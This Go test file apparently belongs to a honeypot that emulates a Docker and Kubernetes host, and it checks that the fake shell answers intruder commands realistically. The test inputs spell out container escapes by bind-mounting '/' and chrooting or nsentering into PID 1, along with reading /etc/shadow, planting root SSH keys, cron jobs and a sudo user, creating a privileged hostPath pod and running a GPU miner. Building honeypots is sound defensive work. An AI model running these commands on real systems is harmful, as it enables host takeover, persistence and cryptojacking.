package sys

import (
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

func (b *seat) lacks(line string, bad ...string) {
	b.t.Helper()
	got := b.run(line)
	for _, x := range bad {
		if strings.Contains(got, x) {
			b.t.Errorf("%s: printed %q in\n%s", line, x, got)
		}
	}
}

// wants fails unless line prints exactly want.
func (b *seat) wants(line, want string) {
	b.t.Helper()
	if got := b.run(line); got != want {
		b.t.Errorf("%s:\n got %q\nwant %q", line, got, want)
	}
}

func TestContainersAreMachinesOfTheirOwn(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := b.run("hostname")
	b.has("docker run --rm alpine cat /etc/os-release", "ID=alpine", "Alpine Linux v3.")
	b.has("docker run --rm ubuntu:24.04 cat /etc/os-release", "ID=ubuntu")
	b.wants("docker run --rm alpine ls -a /.dockerenv", "/.dockerenv\n")
	b.wants("docker run --rm alpine cat /proc/self/cgroup /proc/1/cgroup", "0::/\n0::/\n")
	b.wants("docker run --rm --name c1 -h inner alpine hostname", "inner\n")
	b.lacks("docker run --rm alpine sh -c 'hostname; cat /etc/hostname /etc/passwd; ls / /home /root; ps'", host, "ubuntu", "raid", "dockerd", "containerd")
	b.has("docker run --rm alpine ps", "PID", "ps")
	b.has("docker run --rm alpine ip a", "eth0", "172.17.0.")
	b.has("docker run --rm distroless/static sh; echo $?", "not found in $PATH", "127")
	b.wants("docker run --rm -e A=b -w /srv alpine sh -c 'echo $A $PWD'", "b /srv\n")
	b.lacks("docker ps -a", "alpine", "ubuntu")

	// what is written inside stays there, and lasts
	b.run("docker run -d --name keep alpine sleep 1000")
	b.run("docker exec keep sh -c 'echo secret > /tmp/x'")
	b.wants("docker exec keep cat /tmp/x", "secret\n")
	b.wants("cat /tmp/x 2>&1", "cat: /tmp/x: No such file or directory\n")
	b.has("docker ps", "keep", "sleep 1000", "Up ")
	b.has("ps aux", "sleep 1000", "containerd-shim-runc-v2 -namespace moby -id")
	b.run("echo out > /tmp/y; docker cp /tmp/y keep:/etc/y")
	b.wants("docker exec keep cat /etc/y", "out\n")
	b.run("docker cp keep:/tmp/x /root/x")
	b.wants("docker cp keep:/tmp/x - | tar xOf - x | cmp - /root/x && echo same", "same\n")
	b.wants("docker run -d --name eyes -v /:/host alpine sleep 100 >/dev/null; docker export eyes | tar tf - | grep -c ^host/; docker rm -f eyes >/dev/null", "1\n")
	b.wants("cat /root/x", "secret\n")
	b.has("docker inspect keep", `"Status": "running"`, `"IPAddress": "172.17.0.`)
	b.has("docker rm keep; docker rm -f keep; docker ps -a | grep -c keep", "container is running", "0")
}

func TestContainerEscapes(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := strings.TrimSpace(b.run("hostname"))
	b.has("docker run --rm alpine chroot /mnt sh; echo $?", "chroot: can't execute 'sh': No such file or directory", "127")
	b.has("docker run --rm alpine nsenter -t 1 -m sh; echo $?", "Operation not permitted")
	b.has("docker run --rm alpine mount /dev/md0 /mnt; echo $?", "mount: permission denied (are you root?)\n1\n")
	b.has("docker run --rm ubuntu mount /dev/md0 /mnt; echo $?", "mount: /mnt: permission denied.", "32\n")

	b.wants("docker run --rm -v /:/host -h inner alpine chroot /host sh -c 'hostname; uname -n; cat /etc/hostname; python3 -c \"import os; print(os.uname().nodename)\"; docker run --rm --uts=host alpine hostname; nsenter -t 1 -m -u hostname'", "inner\ninner\n"+host+"\ninner\n"+host+"\n"+host+"\n")
	b.has("docker run --rm -v /:/host alpine sh -c 'cat /host/etc/shadow | head -1'", "root:")
	b.run("docker run --rm -v /:/host alpine sh -c 'mkdir -p /host/root/.ssh; echo ssh-rsa AAAA evil >> /host/root/.ssh/authorized_keys'")
	b.has("cat /root/.ssh/authorized_keys", "ssh-rsa AAAA evil")
	b.run("docker run --rm -v /etc:/e alpine rm /e/motd; docker run --rm --mount type=bind,source=/etc,target=/e alpine touch /e/new")
	b.has("ls /etc/motd /etc/new 2>&1", "cannot access '/etc/motd'", "/etc/new")
	b.wants("docker run --rm --privileged --pid=host alpine nsenter -t 1 -m -u -n -i hostname", host+"\n")
	b.has("docker run --rm --privileged ubuntu sh -c 'mkdir -p /mnt/h; mount $(findmnt -no SOURCE / 2>/dev/null || true) /mnt/h 2>/dev/null; mount /dev/md0 /mnt/h; cat /mnt/h/etc/hostname'", host)
	b.has("docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker docker ps", "CONTAINER ID", "vllm")
	b.has("docker run --rm docker docker ps", "Cannot connect to the Docker daemon")
	b.has("docker run --rm --pid=host alpine ps", "dockerd")
	if len(b.events(Container)) == 0 {
		t.Error("nothing was recorded")
	}
}

// Alpine with the host's disk mounted is how the Docker API is attacked most. Nearly every command is one that busybox has
// too, and is the host's own once inside.
func TestEscapeFromAlpine(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := strings.TrimSpace(b.run("hostname"))
	const root = "uid=0(root) gid=0(root) groups=0(root)\n"
	const inAlpine = "uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)\n"
	b.run("docker pull alpine; docker pull busybox")
	for _, in := range []string{"-v /:/mnt alpine chroot /mnt", "-v /:/mnt busybox chroot /mnt", "--privileged --pid=host alpine nsenter -t 1 -m -u -n -i",
		"--privileged --pid=host alpine nsenter --target 1 --mount --uts --ipc --net --pid --", "--privileged --pid=host alpine nsenter --target=1 -m --"} {
		run, name := "docker run --rm -h inner "+in+" ", "inner" // the kernel's name for it goes with a namespace, not with the files
		if strings.Contains(in, "-u") {
			name = host
		}
		b.wants(run+"id", root)
		b.wants(run+"bash -c id", root)
		b.wants(run+"sh -c 'id; whoami; hostname; head -1 /etc/lsb-release; which crontab wget; echo x | wc -c'", root+"root\n"+name+"\nDISTRIB_ID=Ubuntu\n/usr/bin/crontab\n/usr/bin/wget\n2\n")
		b.wants(run+"nosuch; echo $?", map[bool]string{true: "chroot", false: "nsenter"}[strings.Contains(in, "chroot")]+": can't execute 'nosuch': No such file or directory\n127\n")
		b.wants(run+"sh -c 'nosuch; ls /nosuch'", "sh: 1: nosuch: not found\nls: cannot access '/nosuch': No such file or directory\n")
	}
	b.run("docker run --rm -v /:/mnt alpine chroot /mnt sh -c 'echo \"* * * * * root id\" > /etc/cron.d/x; (crontab -l; echo \"@reboot id\") 2>/dev/null | crontab -; mkdir -p /root/.ssh; echo ssh-rsa AAAA esc >> /root/.ssh/authorized_keys; useradd -m -G sudo evil; chmod 600 /etc/cron.d/x'")
	b.has("cat /etc/cron.d/x; crontab -l; cat /root/.ssh/authorized_keys; id evil", "* * * * * root id", "@reboot id", "ssh-rsa AAAA esc", "(evil)")
	b.wants("docker run --rm -v /:/mnt alpine sh -c 'cp /mnt/usr/bin/id /tmp/a; cp /bin/busybox /mnt/tmp/busybox2; /tmp/a; /mnt/usr/bin/id; chroot /mnt /tmp/busybox2 id'", inAlpine+inAlpine+root)
	for _, e := range b.events(shell.MalwareRun) {
		t.Errorf("one of the machine's own programs was recorded as malware: %s", e.Command)
	}
	b.has("docker run --rm alpine nsenter -t 1 -m id; docker run --rm alpine nsenter --all -t 1 id; docker run --rm alpine chroot /nope", "nsenter: setns(): can't reassociate to namespace 'mnt': Operation not permitted\n",
		"nsenter: unrecognized option: all\nBusyBox v", "chroot: can't change root directory to '/nope': No such file or directory\n")
}

func TestApkBringsWhatItNames(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	b.run("docker pull alpine")
	in := func(s string) string { return "docker run --rm alpine sh -c '" + s + "'" }
	b.wants(in("apk add --no-cache curl bash && echo \"echo hi\" | bash && ls /bin/bash && which curl"), `(1/13) Installing brotli-libs (1.2.1-r0)
(2/13) Installing c-ares (1.34.9-r0)
(3/13) Installing libunistring (1.4.2-r0)
(4/13) Installing libidn2 (2.3.8-r0)
(5/13) Installing nghttp2-libs (1.71.0-r0)
(6/13) Installing libpsl (0.21.5-r3)
(7/13) Installing zstd-libs (1.6.0-r1)
(8/13) Installing libcurl (8.24.0-r0)
(9/13) Installing curl (8.24.0-r0)
(10/13) Installing ncurses-terminfo-base (6.6_p20261114-r0)
(11/13) Installing libncursesw (6.6_p20261114-r0)
(12/13) Installing readline (8.3.3-r1)
(13/13) Installing bash (5.3.9-r2)
  Executing bash-5.3.9-r2.post-install
Executing busybox-1.38.0-r9.trigger
OK: 15.1 MiB in 29 packages
hi
/bin/bash
/usr/bin/curl
`)
	for name, x := range alpineArchive() {
		if len(x.Programs) > 0 && name == x.Name && strings.Contains(" nmap git python3 openssh-client-default docker-cli masscan jq tmux htop socat util-linux-misc coreutils procps-ng iproute2 ", " "+name+" ") {
			b.wants(in("apk add -q "+name+"; ls "+strings.Join(x.Programs, " ")+" >/dev/null && echo ok"), "ok\n")
		}
	}
	b.wants(in("apk add nosuch curl=1; echo $?"), "ERROR: unable to select packages:\n  nosuch (no such package):\n    required by: world[nosuch]\n  curl-8.24.0-r0:\n    breaks: world[curl=1]\n1\n")
	b.wants(in("apk add -q coreutils; ls -l /bin/busybox | wc -l; readlink /bin/ls; busybox | head -c 7; apk del -q coreutils; readlink /bin/ls"), "1\nBusyBox/bin/busybox\n")
	b.has(in("apk add -q -t deps bash; cat /etc/apk/world; apk del deps; bash"), "deps=20", ") Purging bash (5.3.9-r2)\n  Executing bash-5.3.9-r2.pre-deinstall\n(3/5) Purging readline", "OK: 8244 KiB in 16 packages\nsh: bash: not found")
	for _, e := range b.events(shell.MalwareRun) {
		t.Errorf("a program of a package was recorded as malware: %s", e.Command)
	}
}

func TestDetachedContainersReturnAtOnce(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	at := time.Now()
	b.has("docker run -d --name slow -v /:/m alpine sh -c 'echo started; sleep 40; echo late'")
	b.run("docker run -d --name quick alpine sh -c 'echo gone; exit 3'")
	b.run("docker run -dit --name idle ubuntu; docker run -d --name web -p 8088:80 nginx")
	if d := time.Since(at); d > raced.Limit(5*time.Second) {
		t.Errorf("took %s", d)
	}
	b.has("docker ps", "slow", "idle", "web", "0.0.0.0:8088->80/tcp")
	b.lacks("docker ps", "quick")
	b.has("docker ps -a", "Exited (3)")
	b.wants("docker logs quick; docker logs slow", "gone\nstarted\n")
	b.wants("docker wait quick", "3\n")
	b.has("docker restart quick; docker stop web; docker ps -a", "Exited (3)", "Exited (0)")
	b.run("docker rename idle busy; docker commit busy mine:1")
	b.has("docker ps; docker images", "busy", "mine")
	b.has("docker rm -f slow quick busy web")
}

func TestDockerBuildAndCompose(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	b.has("mkdir /b; cd /b; docker build -t x .", "failed to read dockerfile")
	b.has("cd /b; printf 'FROM alpine\\nCOPY a.sh /a.sh\\nRUN echo building; ls /a.sh\\n' > Dockerfile; docker build -t x .", `"/a.sh": not found`)
	b.has("cd /b; echo hi > a.sh; docker build -t x .; docker images", "] RUN echo building", " building", " /a.sh", "naming to docker.io/library/x:latest")
	b.has("cd /b; printf 'services:\\n  app:\\n    image: alpine\\n    command: [\"sleep\",\"900\"]\\n    volumes: [\"/:/h\"]\\n' > compose.yaml; docker compose up -d; docker ps", "Container b-app-1  Started", "b-app-1")
	b.has("cd /b; docker exec b-app-1 ls /h/b", "compose.yaml")
	b.has("cd /b; docker compose down; docker ps -a | grep -c b-app", "Removed", "0")
}

func TestPodsAreContainersToo(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	host := strings.TrimSpace(b.run("hostname"))
	b.has("kubectl run p1 --image=alpine -- sleep 900; kubectl get pods -o wide", "pod/p1 created", "Running", host)
	b.wants("kubectl exec p1 -- hostname", "p1\n")
	b.has("kubectl exec p1 -- cat /etc/os-release /var/run/secrets/kubernetes.io/serviceaccount/token", "ID=alpine", "eyJ")
	b.has("kubectl run p2 --rm -i --image=alpine --restart=Never -- id", "uid=0(root)", `pod "p2" deleted`)
	const y = "apiVersion: v1\\nkind: Pod\\nmetadata: {name: esc}\\nspec:\\n  hostPID: true\\n  containers:\\n  - name: c\\n    image: ubuntu\\n    command: [sleep, \"900\"]\\n    securityContext: {privileged: true}\\n    volumeMounts: [{name: r, mountPath: /host}]\\n  volumes: [{name: r, hostPath: {path: /}}]\\n"
	b.has("printf '"+y+"' | kubectl apply -f -; printf '"+y+"' | kubectl apply -f -", "pod/esc created", "pod/esc unchanged")
	b.wants("kubectl exec esc -- chroot /host cat /etc/hostname", host+"\n")
	b.wants("kubectl exec esc -- nsenter --target 1 --mount --uts --ipc --net --pid -- hostname", host+"\n")
	b.has("kubectl create deployment web --image=nginx --replicas=2; kubectl get deploy,pods", "deployment.apps/web created", "2/2", "pod/web-")
	b.has("kubectl exec deploy/web -- cat /etc/os-release", "debian")
	b.has("kubectl create secret generic s --from-literal=a=b; kubectl get secret s -o jsonpath={.data.a}", "secret/s created", "Yg==")
	b.has("kubectl delete deploy web; kubectl delete pod esc p1; kubectl get pods", `deployment.apps "web" deleted`, "No resources found")
	b.has("kubectl delete pod -n kube-system $(kubectl get pods -n kube-system -o name | grep coredns | head -1 | cut -d/ -f2); kubectl get pods -A | grep -c coredns; kubectl get pods -n kube-system | grep coredns | awk '{print $NF}' | grep -vc d", "deleted", "2\n1") // its set makes another
}

// The GPUs are the machine's: a container sees them as busy as they are, and only not by whom.
func TestContainersShareGPUs(t *testing.T) {
	b := newSeat(t)
	defer b.stop()
	const ask = "nvidia-smi --query-gpu=index,memory.used,power.limit --format=csv,noheader"
	const in = "docker run --rm --gpus all --privileged ubuntu "
	b.run("docker pull -q ubuntu")
	b.wants(in+ask, b.run(ask))
	b.has(in+"nvidia-smi", "No running processes found")
	b.has(in+"nvidia-smi pmon -c 1", "    0          -     -")
	b.run(in + "nvidia-smi -i 0 -pl 700")
	b.has(ask, "0, ", " 700.00 W\n1, ")
	b.wants(in+ask, b.run(ask))
	b.run("docker run -d --gpus all evil/gpu t-rex --algo kawpow")
	mined := b.run(ask)
	b.wants(in+ask, mined)
	b.has("nvidia-smi | tail -9; ps aux | grep rex", "t-rex")
	b.run("docker stop vllm-kimi 2>/dev/null; docker ps -q | xargs docker rm -f")
	if b.run(in+ask) == mined {
		b.t.Error("the memory is still full")
	}
}
